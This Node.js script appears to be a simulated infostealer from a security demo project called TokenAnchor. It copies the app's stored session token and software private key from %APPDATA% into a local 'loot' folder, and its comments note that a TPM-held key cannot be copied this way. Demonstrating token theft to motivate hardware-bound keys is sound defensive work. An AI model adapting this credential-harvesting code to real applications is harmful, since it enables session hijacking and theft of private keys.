// SIMULATED INFOSTEALER — for this project only.
// It targets ONLY TokenAnchor's own files (hardcoded paths). Never adapt it to real apps.
// A real stealer would upload the files to the attacker's server; here, attack/loot/ plays
// the role of "what the attacker received".
const fs = require('node:fs');
const path = require('node:path');

const src = path.join(process.env.APPDATA, 'TokenAnchor');
const loot = path.join(__dirname, 'loot');

fs.rmSync(loot, { recursive: true, force: true }); // fresh loot for each run
fs.mkdirSync(loot);
// session.json = the token. device-key.json = the software private key (only exists in the
// INSECURE fallback mode; a TPM key is not a file, so there is nothing to copy).
for (const file of ['session.json', 'device-key.json']) {
  if (!fs.existsSync(path.join(src, file))) continue;
  fs.copyFileSync(path.join(src, file), path.join(loot, file));
  console.log(`[stealer] copied %APPDATA%\\TokenAnchor\\${file} -> attack/loot/${file}`);
}
